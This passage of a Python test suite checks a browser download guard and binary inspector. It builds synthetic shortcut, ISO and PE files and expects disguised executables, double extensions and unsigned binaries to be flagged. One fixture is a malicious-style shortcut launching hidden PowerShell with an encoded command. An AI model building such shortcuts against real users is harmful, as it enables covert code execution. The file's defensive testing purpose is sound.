            self.assertTrue(any("INVOICE.LNK" in f for f in reps[0]["findings"]))
            self.assertTrue(
                any(
                    "hidden" in f.lower() and "LOADER.DLL" in f
                    for f in reps[0]["findings"]
                )
            )

            self.assertEqual(reps[1]["kind"], "iso9660")
            self.assertEqual(reps[1]["risk_level"], "dangerous")
            self.assertTrue(any("SetupInstaller.exe" in f for f in reps[1]["findings"]))

            self.assertEqual(reps[2]["kind"], "iso9660")
            self.assertEqual(reps[2]["risk_level"], "safe")
            self.assertEqual(reps[2]["findings"], [])

            self.assertEqual(reps[3]["kind"], "iso9660")
            self.assertEqual(reps[3]["risk_level"], "caution")
            self.assertTrue(any("256-entry" in f for f in reps[3]["findings"]))

    def test_pe32_pe64_authenticode_and_disguised_pe_mismatch(self) -> None:
        pe32_unsigned = build_synthetic_pe(pe64=False, with_authenticode=False)
        pe64_signed = build_synthetic_pe(pe64=True, with_authenticode=True)
        pe64_tampered = build_synthetic_pe(pe64=True, tamper_security_oob=True)

        lines = self.run_cmds(
            f"INSPECT_PE {to_hex('tool32.exe')} {to_hex(pe32_unsigned)}",
            f"INSPECT_PE {to_hex('installer64.exe')} {to_hex(pe64_signed)}",
            f"INSPECT_PE {to_hex('tampered.exe')} {to_hex(pe64_tampered)}",
            f"INSPECT_PE {to_hex('vacation.jpg')} {to_hex(pe64_signed)}",
            f"INSPECT_PE {to_hex('invoice.pdf.exe')} {to_hex(pe64_signed)}",
        )
        reps = [json.loads(from_hex(ln)) for ln in lines]

        # PE32 unsigned -> caution
        self.assertEqual(reps[0]["kind"], "pe_binary")
        self.assertFalse(reps[0]["is_pe64"])
        self.assertFalse(reps[0]["has_authenticode_table"])
        self.assertFalse(reps[0]["extension_mismatch"])
        self.assertEqual(reps[0]["risk_level"], "caution")

        # PE32+ signed -> safe, honest signature-table wording
        self.assertEqual(reps[1]["kind"], "pe_binary")
        self.assertTrue(reps[1]["is_pe64"])
        self.assertTrue(reps[1]["has_authenticode_table"])
        self.assertEqual(reps[1]["risk_level"], "safe")
        self.assertIn("signature table present", reps[1]["summary"].lower())
        self.assertIn("windows", reps[1]["summary"].lower())

        # Out-of-bounds Security Directory -> dangerous
        self.assertFalse(reps[2]["has_authenticode_table"])
        self.assertEqual(reps[2]["risk_level"], "dangerous")

        # Disguised PE under .jpg extension -> dangerous + extension_mismatch
        self.assertTrue(reps[3]["extension_mismatch"])
        self.assertEqual(reps[3]["risk_level"], "dangerous")

        # Double-extension .pdf.exe -> dangerous + extension_mismatch
        self.assertTrue(reps[4]["extension_mismatch"])
        self.assertEqual(reps[4]["risk_level"], "dangerous")

        # Large PE (> 64 KiB) on disk: bounded seek verifies Authenticode table + SHA-256.
        with tempfile.TemporaryDirectory(prefix="w20d_pe_", dir=temp_root()) as td:
            big_pe_path = Path(td) / "signed_big.exe"
            big_pe = build_synthetic_pe(
                pe64=True, with_authenticode=True, pad_before_cert=80 * 1024
            )
            big_pe_path.write_bytes(big_pe)
            (line,) = self.run_cmds(f"INSPECT_FILE {to_hex(str(big_pe_path))} 1")
            res = json.loads(from_hex(line))
            self.assertTrue(res["has_authenticode_table"])
            self.assertEqual(res["risk_level"], "safe")
            self.assertEqual(res["sha256_hex"], hashlib.sha256(big_pe).hexdigest())

    def test_download_guard_runtime_integration(self) -> None:
        ext_cases = [
            ("shortcut.lnk", "1"),
            ("DISC.ISO", "1"),
            ("disk.img", "1"),
            ("setup.exe", "1"),
            ("app.msi", "1"),
            ("helper.dll", "1"),
            ("screen.scr", "1"),
            ("archive.zip", "0"),
            ("report.pdf", "0"),
        ]
        out = self.run_cmds(*(f"IS_BIN {to_hex(n)}" for n, _ in ext_cases))
        self.assertEqual(out, [w for _, w in ext_cases])

        with tempfile.TemporaryDirectory(prefix="w20d_guard_", dir=temp_root()) as td:
            root = Path(td)
            evil_lnk = root / "doc.lnk"
            evil_lnk.write_bytes(
                build_synthetic_lnk(
                    local_path=r"C:\Windows\System32\powershell.exe",
                    arguments="-w hidden -enc SQBFAFgA",
                    show_command=7,
                )
            )
            evil_iso = root / "bundle.iso"
            evil_iso.write_bytes(build_synthetic_iso([("RUNME.EXE;1", 0x00)]))
            unsigned_exe = root / "unsigned.exe"
            unsigned_exe.write_bytes(
                build_synthetic_pe(pe64=True, with_authenticode=False)
            )
            signed_exe = root / "signed.exe"
            signed_exe.write_bytes(
                build_synthetic_pe(pe64=True, with_authenticode=True)
            )

            lines = self.run_cmds(
                f"GUARD_INSPECT {to_hex(str(evil_lnk))} 1 1 1 1",
                f"GUARD_INSPECT {to_hex(str(evil_iso))} 1 0 1 0",
                f"GUARD_INSPECT {to_hex(str(unsigned_exe))} 1 0 1 0",
                f"GUARD_INSPECT {to_hex(str(signed_exe))} 1 0 1 0",
            )
            reps = [json.loads(from_hex(ln)) for ln in lines]

            # Malicious .lnk on scam tab -> dangerous + MotW ZoneId=3 enforced!
            self.assertTrue(reps[0]["should_warn"])
            self.assertTrue(reps[0]["is_dangerous"])
            self.assertTrue(
                reps[0]["warning_message"].startswith("This tab looked like a scam. ")
            )
            self.assertNotIn("\u2014", reps[0]["warning_message"])
            if sys.platform == "win32":
                self.assertTrue(reps[0]["sanitized_motw"])
                self.assertEqual(reps[0]["effective_zone_id"], 3)

            # Malicious .iso -> dangerous
            self.assertTrue(reps[1]["should_warn"])
            self.assertTrue(reps[1]["is_dangerous"])

            # Unsigned .exe -> calm caution notice (not is_dangerous)
            self.assertTrue(reps[2]["should_warn"])
            self.assertFalse(reps[2]["is_dangerous"])

            # Signed .exe -> no warning
            self.assertFalse(reps[3]["should_warn"])
            self.assertFalse(reps[3]["is_dangerous"])


class Wave20FuzzerAndChromiumCompileTest(unittest.TestCase):
    def test_fuzz_binary_inspector_standalone_and_libfuzzer_syntax(self) -> None:
        clang_cl = find_clang_cl()
        if not clang_cl:
            self.skipTest("clang-cl not installed")
        vcvars = _probe_cache.find_vcvars()
        if not vcvars:
            self.skipTest("VS 2022 headers not installed")
        env, _cl = _probe_cache._vcvars_env(vcvars)

        with tempfile.TemporaryDirectory(prefix="w20d_fuzz_", dir=temp_root()) as td:
            out_exe = Path(td) / "fuzz_binary_inspector.exe"
            build_cmd = [
                str(clang_cl),
                "/nologo",
                "/std:c++20",
                "/EHsc",
                "/O2",
                "/W3",
                "/WX",
                "/DBORING_FUZZ_STANDALONE",
                "/D_ALLOW_COMPILER_AND_STL_VERSION_MISMATCH",
                f"/I{CORE}",
                str(FUZZ_BINARY_CC),
                str(BINARY_CC),
                f"/Fe:{out_exe}",
                f"/Fo:{td}{os.sep}",
            ]
            built = subprocess.run(
                build_cmd,
                env=env,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=120,
            )
            self.assertEqual(
                built.returncode,
                0,
                f"Standalone fuzzer build failed:\n{built.stdout}\n{built.stderr}",
            )

            ran = subprocess.run(
                [str(out_exe), "--iters=600"],
                cwd=td,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=120,
            )
            self.assertEqual(
                ran.returncode,
                0,
                f"Standalone fuzzer run failed:\n{ran.stdout}\n{ran.stderr}",
            )
            self.assertIn("fuzz_binary_inspector: OK", ran.stdout)

            # LibFuzzer mode strict /Zs /W4 /WX check.
            libfuzz_cmd = [
                str(clang_cl),
                "/nologo",
                "/Zs",
                "/std:c++20",
                "/EHsc",
                "/W4",
                "/WX",
                "/DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION",
                "/clang:-Wall",
                "/clang:-Wextra",
                "/clang:-Wexit-time-destructors",
                "/clang:-Werror",
                f"/I{CORE}",
                str(FUZZ_BINARY_CC),
            ]
            lf = subprocess.run(
                libfuzz_cmd,
                env=env,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=120,
            )
            self.assertEqual(
                lf.returncode,
                0,
                f"libFuzzer /Zs /W4 /WX failed:\n{lf.stdout}\n{lf.stderr}",
            )

    def test_chromium_159_clang_cl_zs_wx_on_all_owned_cc_files(self) -> None:
        if not (CHROMIUM_159_OUT / "build.ninja").is_file():
            self.skipTest(f"Chromium 159 build.ninja missing in {CHROMIUM_159_OUT}")
        fallback_gen = (
            CHROMIUM_159_FALLBACK_GEN
            if (
                CHROMIUM_159_FALLBACK_GEN / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
            else None
        )
        if (
            fallback_gen is None
            and not (
                CHROMIUM_159_OUT / "gen" / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
        ):
            self.skipTest("Chromium 159 generated headers missing")

        targets = (
            (
                BINARY_CC,
                "obj/components/boring/reader/reader/reader_scroll_keeper.obj",
            ),
            (
                DOWNLOAD_GUARD_CC,
                "obj/components/boring/guards/guards/download_guard.obj",
            ),
            (
                SHELF_DATA_CC,
                "obj/chrome/browser/ui/views/side_panel/side_panel/shelf_data.obj",
            ),
            (
                SHELF_VIEW_CC,
                "obj/chrome/browser/ui/views/side_panel/side_panel/boring_shelf_view.obj",
            ),
        )
        for src, like_obj in targets:
            with self.subTest(source=src.name):
                base_cmd = check_compile.ninja_command(CHROMIUM_159_OUT, like_obj)
                cmd = check_compile.retarget(base_cmd, src.resolve(), None)
                if (
                    cmd[0].lower().endswith(("ninja", "ninja.exe"))
                    or cmd[1:3] == ["-t", "msvc"]
                ) and "--" in cmd:
                    cmd = cmd[cmd.index("--") + 1 :]
                if "/" in cmd[0] or "\\" in cmd[0]:
                    cmd[0] = str((CHROMIUM_159_OUT / cmd[0]).resolve())
                if fallback_gen is not None:
                    remapped: list[str] = []
                    for arg in cmd:
                        remapped.append(arg)
                        if arg in ("-Igen", "/Igen"):
                            remapped.append(f"-I{fallback_gen.as_posix()}")
                        elif arg.startswith(("-Igen/", "/Igen/")):
                            remapped.append(f"-I{(fallback_gen / arg[6:]).as_posix()}")
                    cmd = remapped
                cmd.extend(
                    [
                        "/WX",
                        "/clang:-Wall",
                        "/clang:-Wextra",
                        "/clang:-Wno-missing-field-initializers",
                        "/clang:-Wmissing-designated-field-initializers",
                        "/clang:-Wno-unused-parameter",
                        "/clang:-Wexit-time-destructors",
                        "/clang:-Werror",
                    ]
                )
                done = subprocess.run(
                    cmd,
                    cwd=CHROMIUM_159_OUT,
                    capture_output=True,
                    text=True,
                    encoding="utf-8",
                    errors="replace",
                    timeout=180,
                )
                self.assertEqual(
                    done.returncode,
                    0,
                    f"Chromium 159 clang-cl /Zs /WX failed on {src.name}:\n"
                    f"STDOUT:\n{done.stdout}\nSTDERR:\n{done.stderr}",
                )


if __name__ == "__main__":
    unittest.main()
